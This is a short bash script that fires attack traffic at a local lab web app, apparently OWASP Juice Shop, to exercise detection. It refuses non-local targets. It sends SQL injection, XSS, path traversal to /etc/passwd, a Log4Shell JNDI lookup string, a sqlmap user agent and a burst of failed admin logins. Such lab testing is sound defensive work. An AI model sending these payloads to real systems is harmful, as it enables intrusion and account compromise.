#!/usr/bin/env bash
# Generates attack traffic against the local lab ONLY (http://localhost:8080).
# Never point this at systems you don't own or have written permission to test.
set -euo pipefail
T=${TARGET:-http://localhost:8080}
case "$T" in http://localhost*|http://127.0.0.1*) ;; *) echo "Refusing non-local target: $T"; exit 1;; esac

echo "[*] SQLi";      curl -s -o /dev/null -w "%{http_code}\n" "$T/rest/products/search?q=%27%20OR%201%3D1--"
echo "[*] XSS";       curl -s -o /dev/null -w "%{http_code}\n" "$T/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
echo "[*] Traversal"; curl -s -o /dev/null -w "%{http_code}\n" --path-as-is "$T/../../../../etc/passwd"
echo "[*] Log4Shell"; curl -s -o /dev/null -w "%{http_code}\n" -A '${jndi:ldap://127.0.0.1/a}' "$T/"
echo "[*] Scanner UA";curl -s -o /dev/null -w "%{http_code}\n" -A 'sqlmap/1.8' "$T/"
echo "[*] Brute force (15 failed logins)"
for i in $(seq 1 15); do
  curl -s -o /dev/null -w "%{http_code} " -H 'Content-Type: application/json' \
    -d '{"email":"admin@juice-sh.op","password":"wrong'"$i"'"}' "$T/rest/user/login"
done; echo
